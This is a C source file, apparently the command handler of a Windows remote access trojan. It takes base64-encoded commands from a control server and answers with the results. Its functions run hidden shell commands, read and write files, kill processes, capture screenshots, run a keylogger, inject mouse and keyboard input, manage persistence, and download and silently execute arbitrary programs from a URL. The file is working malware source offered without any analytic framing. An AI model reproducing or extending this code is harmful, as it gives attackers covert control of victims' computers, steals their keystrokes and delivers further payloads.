#include "cmds.h"
#include "net.h"
#include "persist.h"
#include "screen.h"
#include "keylog.h"
#include "chat.h"

#include <tlhelp32.h>
#include <urlmon.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct {
    char reqid[64];
    char cmd[32];
    unsigned char *args;    
    size_t arglen;
} cmd_job_t;

typedef int (*cmd_fn)(const cmd_job_t *job, char **payload, size_t *plen);

static int mk_err(char **payload, size_t *plen, const char *msg)
{
    size_t n = strlen(msg);
    char *b = (char *)malloc(n + 1);
    if (!b) {
        *payload = NULL;
        *plen = 0;
        return 0;
    }
    memcpy(b, msg, n + 1);
    *payload = b;
    *plen = n;
    return 0;
}

static int mk_ok(char **payload, size_t *plen, const void *data, size_t n)
{
    char *b = (char *)malloc(n + 1);
    if (!b)
        return mk_err(payload, plen, "bellek hatasi");
    if (n && data)
        memcpy(b, data, n);
    b[n] = '\0';
    *payload = b;
    *plen = n;
    return 1;
}

typedef struct {
    char *b;
    size_t len;
    size_t cap;
} dbuf_t;

static int dbuf_init(dbuf_t *d, size_t cap)
{
    if (cap < 256)
        cap = 256;
    d->b = (char *)malloc(cap);
    if (!d->b) {
        d->len = d->cap = 0;
        return -1;
    }
    d->cap = cap;
    d->len = 0;
    d->b[0] = '\0';
    return 0;
}

static int dbuf_add(dbuf_t *d, const void *data, size_t n)
{
    if (!d->b)
        return -1;
    if (d->len + n + 1 > d->cap) {
        size_t ncap = d->cap * 2;
        char *nb;
        while (ncap < d->len + n + 1)
            ncap *= 2;
        if (ncap > ABRI_MAX_LINE) {
            if (d->len + n + 1 > ABRI_MAX_LINE)
                return -1;     
            ncap = ABRI_MAX_LINE;
        }
        nb = (char *)realloc(d->b, ncap);
        if (!nb)
            return -1;
        d->b = nb;
        d->cap = ncap;
    }
    if (n)
        memcpy(d->b + d->len, data, n);
    d->len += n;
    d->b[d->len] = '\0';
    return 0;
}

static void dbuf_free(dbuf_t *d)
{
    free(d->b);
    d->b = NULL;
    d->len = d->cap = 0;
}

static void utf8_sanitize(char *s)
{
    util_sanitize(s);
}

#define SHELL_MAX (4u * 1024u * 1024u)
#define SHELL_KILL_MS 25000u

static int cmd_shell(const cmd_job_t *job, char **payload, size_t *plen)
{
    wchar_t *wcmd;
    wchar_t *cmdline;
    size_t need;
    SECURITY_ATTRIBUTES sa;
    HANDLE rd = INVALID_HANDLE_VALUE, wr = INVALID_HANDLE_VALUE;
    HANDLE nul = INVALID_HANDLE_VALUE;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    dbuf_t out;
    DWORD start;
    int rc;
    int killed = 0;

    wcmd = util_utf8_to_wide_n((const char *)job->args, job->arglen, NULL);
    if (!wcmd)
        return mk_err(payload, plen, "gecersiz komut");

    need = wcslen(wcmd) + 64;
    cmdline = (wchar_t *)malloc(need * sizeof(wchar_t));
    if (!cmdline) {
        free(wcmd);
        return mk_err(payload, plen, "bellek hatasi");
    }
    _snwprintf(cmdline, need, L"cmd.exe /C chcp 65001 >nul & %s", wcmd);
    cmdline[need - 1] = L'\0';
    free(wcmd);

    memset(&sa, 0, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;

    if (!CreatePipe(&rd, &wr, &sa, 0)) {
        free(cmdline);
        return mk_err(payload, plen, "pipe olusturulamadi");
    }
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);

    nul = CreateFileW(L"NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                      &sa, OPEN_EXISTING, 0, NULL);

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = (nul != INVALID_HANDLE_VALUE) ? nul : NULL;
    si.hStdOutput = wr;
    si.hStdError = wr;
    memset(&pi, 0, sizeof(pi));

    if (!CreateProcessW(NULL, cmdline, NULL, NULL, TRUE, CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi)) {
        CloseHandle(rd);
        CloseHandle(wr);
        if (nul != INVALID_HANDLE_VALUE)
            CloseHandle(nul);
        free(cmdline);
        return mk_err(payload, plen, "cmd baslatilamadi");
    }
    free(cmdline);
    CloseHandle(wr);
    wr = INVALID_HANDLE_VALUE;
    if (nul != INVALID_HANDLE_VALUE)
        CloseHandle(nul);
    CloseHandle(pi.hThread);

    if (dbuf_init(&out, 4096) != 0) {
        CloseHandle(rd);
        CloseHandle(pi.hProcess);
        return mk_err(payload, plen, "bellek hatasi");
    }

    start = GetTickCount();
    rc = 1;
    for (;;) {
        DWORD avail = 0;
        DWORD got = 0;

        if (PeekNamedPipe(rd, NULL, 0, NULL, &avail, NULL) && avail > 0) {
            char tmp[4096];
            DWORD toread = avail > sizeof(tmp) ? (DWORD)sizeof(tmp) : avail;
            if (!ReadFile(rd, tmp, toread, &got, NULL) || got == 0)
                break;
            if (out.len + got > SHELL_MAX) {
                if (!killed) {
                    TerminateProcess(pi.hProcess, 1);
                    killed = 1;
                }
                break;
            }
            if (dbuf_add(&out, tmp, got) != 0)
                break;
            continue;
        }

        {
            DWORD code = 0;
            if (GetExitCodeProcess(pi.hProcess, &code) && code != STILL_ACTIVE) {
                if (PeekNamedPipe(rd, NULL, 0, NULL, &avail, NULL) && avail > 0)
                    continue;
                break;
            }
        }

        if (!killed && (GetTickCount() - start) > SHELL_KILL_MS) {
            TerminateProcess(pi.hProcess, 1);
            killed = 1;
        }
        if (killed && (GetTickCount() - start) > SHELL_KILL_MS + 3000)
            break;
        Sleep(30);
    }

    CloseHandle(rd);
    CloseHandle(pi.hProcess);

    rc = mk_ok(payload, plen, out.b ? out.b : "", out.len);
    dbuf_free(&out);
    return rc;
}

typedef struct {
    DWORD cb;
    DWORD PageFaultCount;
    SIZE_T PeakWorkingSetSize;
    SIZE_T WorkingSetSize;
    SIZE_T QuotaPeakPagedPoolUsage;
    SIZE_T QuotaPagedPoolUsage;
    SIZE_T QuotaPeakNonPagedPoolUsage;
    SIZE_T QuotaNonPagedPoolUsage;
    SIZE_T PagefileUsage;
    SIZE_T PeakPagefileUsage;
} PMC;

typedef BOOL (WINAPI *gpmi_fn)(HANDLE, PMC *, DWORD);

static SIZE_T proc_mem(DWORD pid)
{
    static gpmi_fn fn = NULL;
    static int resolved = 0;
    HANDLE h;
    PMC pmc;
    SIZE_T mem = 0;

    if (!resolved) {
        HMODULE k = GetModuleHandleW(L"kernel32.dll");
        if (k) {
            fn = (gpmi_fn)GetProcAddress(k, "K32GetProcessMemoryInfo");
            if (!fn)
                fn = (gpmi_fn)GetProcAddress(k, "GetProcessMemoryInfo");
        }
        resolved = 1;
    }
    if (!fn)
        return 0;

    h = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!h)
        return 0;
    memset(&pmc, 0, sizeof(pmc));
    pmc.cb = sizeof(pmc);
    if (fn(h, &pmc, sizeof(pmc)))
        mem = pmc.WorkingSetSize;
    CloseHandle(h);
    return mem;
}

static int proc_path(DWORD pid, wchar_t *out, size_t cap)
{
    HANDLE h;
    DWORD n;
    int r;

    h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h)
        return -1;
    n = (DWORD)cap;
    r = QueryFullProcessImageNameW(h, 0, out, &n);
    CloseHandle(h);
    return r ? 0 : -1;
}

static int cmd_ps(const cmd_job_t *job, char **payload, size_t *plen)
{
    HANDLE snap;
    PROCESSENTRY32W pe;
    dbuf_t out;
    int rc;
    int first = 1;

    (void)job;
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return mk_err(payload, plen, "snapshot alinamadi");

    if (dbuf_init(&out, 8192) != 0) {
        CloseHandle(snap);
        return mk_err(payload, plen, "bellek hatasi");
    }

    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            wchar_t wpath[MAX_PATH];
            char *name, *path;
            char line[MAX_PATH * 2 + 128];
            int n;
            unsigned long long kb;

            wpath[0] = L'\0';
            proc_path(pe.th32ProcessID, wpath, MAX_PATH);

            name = util_wide_to_utf8(pe.szExeFile);
            path = util_wide_to_utf8(wpath);
            if (!name || !path) {
                free(name);
                free(path);
                continue;
            }
            utf8_sanitize(name);
            utf8_sanitize(path);

            kb = (unsigned long long)(proc_mem(pe.th32ProcessID) / 1024);

            n = _snprintf(line, sizeof(line), "%s\t%lu\t%llu\t%s", name,
                          (unsigned long)pe.th32ProcessID, kb, path);
            free(name);
            free(path);
            if (n < 0 || (size_t)n >= sizeof(line))
                continue;
            if (!first && dbuf_add(&out, "\n", 1) != 0)
                break;
            if (dbuf_add(&out, line, (size_t)n) != 0)
                break;
            first = 0;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);

    rc = mk_ok(payload, plen, out.b ? out.b : "", out.len);
    dbuf_free(&out);
    return rc;
}

static int cmd_kill(const cmd_job_t *job, char **payload, size_t *plen)
{
    DWORD pid;
    HANDLE h;

    if (job->arglen == 0)
        return mk_err(payload, plen, "pid eksik");
    pid = (DWORD)strtoul((const char *)job->args, NULL, 10);
    if (pid == 0)
        return mk_err(payload, plen, "gecersiz pid");
    if (pid == GetCurrentProcessId())
        return mk_err(payload, plen, "kendi pid'si");

    h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!h)
        return mk_err(payload, plen, "process acilamadi (yetki/yok)");
    if (!TerminateProcess(h, 1)) {
        CloseHandle(h);
        return mk_err(payload, plen, "kill basarisiz");
    }
    CloseHandle(h);
    return mk_ok(payload, plen, "", 0);
}

static void filetime_str(const FILETIME *ft, char *out, size_t cap)
{
    SYSTEMTIME st;
    FILETIME lt;

    if (!FileTimeToLocalFileTime(ft, &lt) || !FileTimeToSystemTime(&lt, &st)) {
        _snprintf(out, cap, "0000-00-00 00:00:00");
        out[cap - 1] = '\0';
        return;
    }
    _snprintf(out, cap, "%04u-%02u-%02u %02u:%02u:%02u",
              (unsigned)st.wYear, (unsigned)st.wMonth, (unsigned)st.wDay,
              (unsigned)st.wHour, (unsigned)st.wMinute, (unsigned)st.wSecond);
    out[cap - 1] = '\0';
}

static int cmd_ls(const cmd_job_t *job, char **payload, size_t *plen)
{
    wchar_t path[MAX_PATH];
    wchar_t pattern[MAX_PATH + 8];
    WIN32_FIND_DATAW fd;
    HANDLE h;
    dbuf_t out;
    int first = 1;
    int rc;

    if (job->arglen > 0) {
        wchar_t *w = util_utf8_to_wide_n((const char *)job->args, job->arglen,
                                         NULL);
        if (!w)
            return mk_err(payload, plen, "gecersiz yol");
        if (wcslen(w) >= MAX_PATH) {
            free(w);
            return mk_err(payload, plen, "yol cok uzun");
        }
        wcscpy(path, w);
        free(w);
    } else {
        wcscpy(path, L"C:\\");
    }

    {
        size_t n = wcslen(path);
        if (n > 0 && path[n - 1] != L'\\' && path[n - 1] != L'/') {
            if (n + 1 >= MAX_PATH)
                return mk_err(payload, plen, "yol cok uzun");
            path[n] = L'\\';
            path[n + 1] = L'\0';
        }
        if (wcslen(path) + 1 >= MAX_PATH + 8)
            return mk_err(payload, plen, "yol cok uzun");
        _snwprintf(pattern, MAX_PATH + 8, L"%s*", path);
        pattern[MAX_PATH + 7] = L'\0';
    }

    h = FindFirstFileW(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) {
        char *u = util_wide_to_utf8(path);
        char msg[512];
        _snprintf(msg, sizeof(msg), "listelenemedi: %s",
                  u ? u : "?");
        msg[sizeof(msg) - 1] = '\0';
        free(u);
        return mk_err(payload, plen, msg);
    }

    if (dbuf_init(&out, 8192) != 0) {
        FindClose(h);
        return mk_err(payload, plen, "bellek hatasi");
    }

    do {
        char *name;
        char date[32];
        char line[MAX_PATH * 2 + 96];
        int n;
        unsigned long long sz = 0;
        const char *kind;

        if (wcscmp(fd.cFileName, L".") == 0 ||
            wcscmp(fd.cFileName, L"..") == 0)
            continue;

        name = util_wide_to_utf8(fd.cFileName);
        if (!name)
            continue;
        utf8_sanitize(name);

        kind = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ? "D" : "F";
        if (kind[0] == 'F')
            sz = ((unsigned long long)fd.nFileSizeHigh << 32) |
                 fd.nFileSizeLow;
        filetime_str(&fd.ftLastWriteTime, date, sizeof(date));

        n = _snprintf(line, sizeof(line), "%s\t%llu\t%s\t%s", name, sz, kind,
                      date);
        free(name);
        if (n < 0 || (size_t)n >= sizeof(line))
            continue;
        if (!first && dbuf_add(&out, "\n", 1) != 0)
            break;
        if (dbuf_add(&out, line, (size_t)n) != 0)
            break;
        first = 0;
    } while (FindNextFileW(h, &fd));

    FindClose(h);
    rc = mk_ok(payload, plen, out.b ? out.b : "", out.len);
    dbuf_free(&out);
    return rc;
}

static int cmd_read(const cmd_job_t *job, char **payload, size_t *plen)
{
    wchar_t *w;
    unsigned char *data = NULL;
    size_t len = 0;
    int rc;

    if (job->arglen == 0)
        return mk_err(payload, plen, "yol eksik");
    w = util_utf8_to_wide_n((const char *)job->args, job->arglen, NULL);
    if (!w)
        return mk_err(payload, plen, "gecersiz yol");
    if (util_file_read(w, &data, &len) != 0) {
        free(w);
        return mk_err(payload, plen, "dosya okunamadi");
    }
    free(w);
    rc = mk_ok(payload, plen, data, len);
    free(data);
    return rc;
}

static int cmd_write(const cmd_job_t *job, char **payload, size_t *plen)
{
    const unsigned char *nl;
    wchar_t *w;
    size_t pathlen;
    int rc;

    if (job->arglen == 0)
        return mk_err(payload, plen, "yol eksik");

    nl = (const unsigned char *)memchr(job->args, '\n', job->arglen);
    if (!nl)
        return mk_err(payload, plen, "bicim: yol\\nveri");

    pathlen = (size_t)(nl - job->args);
    if (pathlen == 0)
        return mk_err(payload, plen, "yol eksik");

    w = util_utf8_to_wide_n((const char *)job->args, pathlen, NULL);
    if (!w)
        return mk_err(payload, plen, "gecersiz yol");

    if (util_file_write(w, nl + 1, job->arglen - pathlen - 1) != 0) {
        free(w);
        return mk_err(payload, plen, "dosya yazilamadi");
    }
    free(w);
    rc = mk_ok(payload, plen, "", 0);
    return rc;
}

static int cmd_screenshot(const cmd_job_t *job, char **payload, size_t *plen)
{
    unsigned char *data = NULL;
    size_t len = 0;
    int rc;

    (void)job;
    if (screen_capture(&data, &len) != 0)
        return mk_err(payload, plen, "ekran alinamadi");
    rc = mk_ok(payload, plen, data, len);
    free(data);
    return rc;
}

static int cmd_keylog(const cmd_job_t *job, char **payload, size_t *plen)
{
    char *args = (char *)job->args;

    if (job->arglen == 0)
        return mk_err(payload, plen, "start|stop|fetch");

    if (job->arglen == 5 && memcmp(args, "start", 5) == 0) {
        keylog_start();
        return mk_ok(payload, plen, "", 0);
    }
    if (job->arglen == 4 && memcmp(args, "stop", 4) == 0) {
        keylog_stop();
        return mk_ok(payload, plen, "", 0);
    }
    if (job->arglen == 5 && memcmp(args, "fetch", 5) == 0) {
        char *buf = NULL;
        size_t len = 0;
        if (keylog_fetch(&buf, &len) != 0)
            return mk_err(payload, plen, "buffer okunamadi");
        *payload = buf;
        *plen = len;
        return 1;
    }
    return mk_err(payload, plen, "bilinmeyen keylog komutu");
}

static int cmd_click(const cmd_job_t *job, char **payload, size_t *plen)
{
    int x = 0, y = 0;

    if (job->arglen == 0 || job->arglen > 64)
        return mk_err(payload, plen, "bicim: x,y");
    if (sscanf((const char *)job->args, "%d,%d", &x, &y) != 2)
        return mk_err(payload, plen, "bicim: x,y");

    if (!SetCursorPos(x, y))
        return mk_err(payload, plen, "SetCursorPos basarisiz");

    mouse_event(MOUSEEVENTF_LEFTDOWN, 0, 0, 0, 0);
    Sleep(20);
    mouse_event(MOUSEEVENTF_LEFTUP, 0, 0, 0, 0);
    return mk_ok(payload, plen, "", 0);
}

static int cmd_type(const cmd_job_t *job, char **payload, size_t *plen)
{
    wchar_t *w;
    int nchars = 0;
    int i;
    INPUT batch[128];
    int bi = 0;

    if (job->arglen == 0)
        return mk_ok(payload, plen, "", 0);

    w = util_utf8_to_wide_n((const char *)job->args, job->arglen, &nchars);
    if (!w)
        return mk_err(payload, plen, "gecersiz metin");
    if (nchars == 0) {
        free(w);
        return mk_ok(payload, plen, "", 0);
    }

    for (i = 0; i < nchars; i++) {
        if (w[i] == L'\0')
            continue;
        memset(&batch[bi], 0, sizeof(INPUT));
        batch[bi].type = INPUT_KEYBOARD;
        batch[bi].ki.wVk = 0;
        batch[bi].ki.wScan = (WORD)w[i];
        batch[bi].ki.dwFlags = KEYEVENTF_UNICODE;
        bi++;
        if (bi == (int)(sizeof(batch) / sizeof(batch[0]))) {
            SendInput((UINT)bi, batch, sizeof(INPUT));
            bi = 0;
        }
    }
    if (bi > 0)
        SendInput((UINT)bi, batch, sizeof(INPUT));

    free(w);
    return mk_ok(payload, plen, "", 0);
}

static int cmd_key(const cmd_job_t *job, char **payload, size_t *plen)
{
    static const struct {
        const char *name;
        int vk;
    } table[] = {
        {"ENTER", VK_RETURN}, {"ESC", VK_ESCAPE},   {"TAB", VK_TAB},
        {"UP", VK_UP},        {"DOWN", VK_DOWN},    {"LEFT", VK_LEFT},
        {"RIGHT", VK_RIGHT},  {"DEL", VK_DELETE},   {"BS", VK_BACK},
        {"WIN", VK_LWIN},     {"CTRL", VK_CONTROL}, {"ALT", VK_MENU}
    };
    size_t i;
    INPUT in[2];

    if (job->arglen == 0 || job->arglen > 16)
        return mk_err(payload, plen, "gecersiz tus");

    for (i = 0; i < sizeof(table) / sizeof(table[0]); i++) {
        size_t nl = strlen(table[i].name);
        if (nl != job->arglen)
            continue;
        if (memcmp(table[i].name, job->args, nl) != 0)
            continue;

        memset(in, 0, sizeof(in));
        in[0].type = INPUT_KEYBOARD;
        in[0].ki.wVk = (WORD)table[i].vk;
        in[1].type = INPUT_KEYBOARD;
        in[1].ki.wVk = (WORD)table[i].vk;
        in[1].ki.dwFlags = KEYEVENTF_KEYUP;
        if (SendInput(2, in, sizeof(INPUT)) != 2)
            return mk_err(payload, plen, "SendInput basarisiz");
        return mk_ok(payload, plen, "", 0);
    }
    return mk_err(payload, plen, "bilinmeyen tus");
}

static int cmd_persist(const cmd_job_t *job, char **payload, size_t *plen)
{
    char *args = (char *)job->args;

    if (job->arglen == 6 && memcmp(args, "status", 6) == 0) {
        char buf[1024];
        memset(buf, 0, sizeof(buf));
        if (persist_status(buf, sizeof(buf)) != 0)
            return mk_err(payload, plen, "durum alinamadi");
        return mk_ok(payload, plen, buf, strlen(buf));
    }
    if (job->arglen == 6 && memcmp(args, "enable", 6) == 0) {
        if (persist_enable() != 0)
            return mk_err(payload, plen, "etkinlestirilemedi");
        return mk_ok(payload, plen, "", 0);
    }
    if (job->arglen == 7 && memcmp(args, "disable", 7) == 0) {
        if (persist_disable() != 0)
            return mk_err(payload, plen, "devre disi birakilamadi");
        return mk_ok(payload, plen, "", 0);
    }
    return mk_err(payload, plen, "status|enable|disable");
}

static int cmd_uninstall(const cmd_job_t *job, char **payload, size_t *plen)
{
    (void)job;
    (void)payload;
    (void)plen;
    return mk_ok(payload, plen, "", 0);   
}

static int cmd_chat(const cmd_job_t *job, char **payload, size_t *plen)
{
    char *args = (char *)job->args;
    size_t n = job->arglen;

    if (n == 0)
        return mk_err(payload, plen, "open|close|status|send|file|fetch");

    if (n == 4 && memcmp(args, "open", 4) == 0) {
        chat_open();
        return mk_ok(payload, plen, "", 0);
    }
    if (n == 5 && memcmp(args, "close", 5) == 0) {
        chat_close();
        return mk_ok(payload, plen, "", 0);
    }
    if (n == 6 && memcmp(args, "status", 6) == 0) {
        const char *s = chat_is_open() ? "open" : "closed";
        return mk_ok(payload, plen, s, strlen(s));
    }
    if (n >= 4 && memcmp(args, "send", 4) == 0 &&
        (n == 4 || args[4] == '\t')) {
        const char *msg = (n == 4) ? "" : (const char *)(args + 5);
        chat_recv_text(msg);
        return mk_ok(payload, plen, "", 0);
    }
    if (n >= 4 && memcmp(args, "file", 4) == 0 &&
        (n == 4 || args[4] == '\t')) {
        const char *rest = (n == 4) ? "" : (const char *)(args + 5);
        const char *nl = (const char *)memchr(rest, '\n', n - 5);
        if (!nl) {
            return mk_err(payload, plen, "file biçim: ad\\nveri");
        }
        {
            size_t namelen = (size_t)(nl - rest);
            char *name = (char *)malloc(namelen + 1);
            const unsigned char *fdata = (const unsigned char *)(nl + 1);
            size_t flen = n - 5 - namelen - 1;
            if (!name)
                return mk_err(payload, plen, "bellek hatasi");
            memcpy(name, rest, namelen);
            name[namelen] = '\0';
            util_sanitize(name);
            {
                char *p = name;
                while (*p) {
                    if (*p == '/' || *p == '\\') *p = '_';
                    p++;
                }
            }
            if (chat_recv_file(name, fdata, flen) != 0) {
                free(name);
                return mk_err(payload, plen, "dosya kaydedilemedi");
            }
            chat_queue_file(name, fdata, flen);
            free(name);
            return mk_ok(payload, plen, "", 0);
        }
    }
    if (n == 5 && memcmp(args, "fetch", 5) == 0) {
        char *buf = NULL;
        size_t len = 0;
        if (chat_fetch(&buf, &len) != 0)
            return mk_err(payload, plen, "kuyruk okunamadi");
        *payload = buf;
        *plen = len;
        return 1;
    }
    return mk_err(payload, plen, "open|close|status|send|file|fetch");
}

static int cmd_dlrun(const cmd_job_t *job, char **payload, size_t *plen)
{
    wchar_t wurl[2048];
    wchar_t wtmp[MAX_PATH];
    wchar_t wpath[MAX_PATH];
    const char *url = (const char *)job->args;
    size_t n;
    size_t i, j;
    HRESULT hr;
    wchar_t *slash;
    wchar_t *cmdline;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    DWORD exit = 0;
    int started = 0;

    if (job->arglen == 0)
        return mk_err(payload, plen, "url eksik");

    if (memcmp(url, "http://", 7) != 0 && memcmp(url, "https://", 8) != 0)
        return mk_err(payload, plen, "sadece http/https");

    n = MultiByteToWideChar(CP_UTF8, 0, url, (int)job->arglen, NULL, 0);
    if (n <= 0 || n >= (size_t)2048)
        return mk_err(payload, plen, "gecersiz url");
    MultiByteToWideChar(CP_UTF8, 0, url, (int)job->arglen, wurl, (int)n);
    wurl[n] = L'\0';

    if (GetTempPathW(MAX_PATH, wtmp) == 0 || GetTempPathW(MAX_PATH, wtmp) > MAX_PATH)
        return mk_err(payload, plen, "temp klasoru bulunamadi");

    slash = wcsrchr(wurl, L'/');
    {
        wchar_t fname[MAX_PATH];
        size_t tlen, flen;

        if (slash && slash[1]) {
            size_t fn = wcslen(slash + 1);
            wchar_t *d = fname;
            const wchar_t *s = slash + 1;
            for (i = 0; i < fn && *s && d < fname + MAX_PATH - 2; i++, s++) {
                wchar_t c = *s;
                if (c == L'\\' || c == L'/' || c == L':' || c == L'*' ||
                    c == L'?' || c == L'"' || c == L'<' || c == L'>' || c == L'|')
                    c = L'_';
                *d++ = c;
            }
            *d = L'\0';
            flen = wcslen(fname);
        } else {
            _snwprintf(fname, MAX_PATH, L"abri_%08lx.exe", GetTickCount());
            flen = wcslen(fname);
        }
        tlen = wcslen(wtmp);
        if (tlen + flen < MAX_PATH - 1) {
            memcpy(wpath, wtmp, tlen * sizeof(wchar_t));
            memcpy(wpath + tlen, fname, (flen + 1) * sizeof(wchar_t));
        } else {
            return mk_err(payload, plen, "yol cok uzun");
        }
    }
    wpath[MAX_PATH - 1] = L'\0';

    hr = URLDownloadToFileW(NULL, wurl, wpath, 0, NULL);
    if (hr != S_OK)
        return mk_err(payload, plen, "indirme basarisiz");

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    {
        size_t clen = wcslen(wpath) + 16;
        cmdline = (wchar_t *)malloc(clen * sizeof(wchar_t));
        if (!cmdline)
            return mk_err(payload, plen, "bellek hatasi");
        _snwprintf(cmdline, clen, L"\"%s\"", wpath);
        cmdline[clen - 1] = L'\0';
    }

    if (CreateProcessW(NULL, cmdline, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                       NULL, NULL, &si, &pi)) {
        started = 1;
        WaitForSingleObject(pi.hProcess, 5000);
        GetExitCodeProcess(pi.hProcess, &exit);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    free(cmdline);

    if (!started)
        return mk_err(payload, plen, "calistirilmadi");

    {
        char upath[512];
        int m = WideCharToMultiByte(CP_UTF8, 0, wpath, -1, upath,
                                    (int)sizeof(upath), NULL, NULL);
        if (m > 0) upath[m - 1] = '\0'; else upath[0] = '\0';
        return mk_ok(payload, plen, upath, strlen(upath));
    }
}

static const struct {
    const char *name;
    cmd_fn fn;
} g_table[] = {
    {"shell", cmd_shell},
    {"ps", cmd_ps},
    {"kill", cmd_kill},
    {"ls", cmd_ls},
    {"read", cmd_read},
    {"write", cmd_write},
    {"screenshot", cmd_screenshot},
    {"keylog", cmd_keylog},
    {"click", cmd_click},
    {"type", cmd_type},
    {"key", cmd_key},
    {"persist", cmd_persist},
    {"uninstall", cmd_uninstall},
    {"chat", cmd_chat},
    {"dlrun", cmd_dlrun}
};

static DWORD WINAPI cmd_thread(LPVOID p)
{
    cmd_job_t *job = (cmd_job_t *)p;
    char *payload = NULL;
    size_t plen = 0;
    int okr = 0;
    size_t i;

    if (strcmp(job->cmd, "uninstall") == 0) {
        chat_shutdown();
        net_send_resp(job->reqid, 1, "", 0);
        free(job->args);
        free(job);
        persist_uninstall_and_exit();
        return 0;
    }

    for (i = 0; i < sizeof(g_table) / sizeof(g_table[0]); i++) {
        if (strcmp(g_table[i].name, job->cmd) == 0) {
            okr = g_table[i].fn(job, &payload, &plen);
            break;
        }
    }
    if (i == sizeof(g_table) / sizeof(g_table[0]))
        okr = mk_err(&payload, &plen, "bilinmeyen komut");

    net_send_resp(job->reqid, okr, payload, plen);

    free(payload);
    free(job->args);
    free(job);
    return 0;
}

void cmds_handle_line(const char *line)
{
    const char *p, *t1, *t2;
    cmd_job_t *job;
    unsigned char *raw;
    size_t rlen = 0;
    size_t n;
    HANDLE th;

    if (!line || strncmp(line, "CMD\t", 4) != 0)
        return;
    p = line + 4;

    t1 = strchr(p, '\t');
    if (!t1)
        return;
    t2 = strchr(t1 + 1, '\t');
    if (!t2)
        return;

    job = (cmd_job_t *)calloc(1, sizeof(cmd_job_t));
    if (!job)
        return;

    n = (size_t)(t1 - p);
    if (n >= sizeof(job->reqid))
        n = sizeof(job->reqid) - 1;
    memcpy(job->reqid, p, n);
    job->reqid[n] = '\0';

    n = (size_t)(t2 - (t1 + 1));
    if (n >= sizeof(job->cmd))
        n = sizeof(job->cmd) - 1;
    memcpy(job->cmd, t1 + 1, n);
    job->cmd[n] = '\0';

    raw = util_b64_decode(t2 + 1, strlen(t2 + 1), &rlen);
    if (!raw) {
        const char *m = "gecersiz args (b64)";
        net_send_resp(job->reqid, 0, m, strlen(m));
        free(job);
        return;
    }
    job->args = (unsigned char *)malloc(rlen + 1);
    if (!job->args) {
        const char *m = "bellek hatasi";
        free(raw);
        net_send_resp(job->reqid, 0, m, strlen(m));
        free(job);
        return;
    }
    if (rlen)
        memcpy(job->args, raw, rlen);
    job->args[rlen] = '\0';
    job->arglen = rlen;
    free(raw);

    th = CreateThread(NULL, 0, cmd_thread, job, 0, NULL);
    if (!th) {
        const char *m = "thread olusturulamadi";
        net_send_resp(job->reqid, 0, m, strlen(m));
        free(job->args);
        free(job);
        return;
    }
    CloseHandle(th);
}
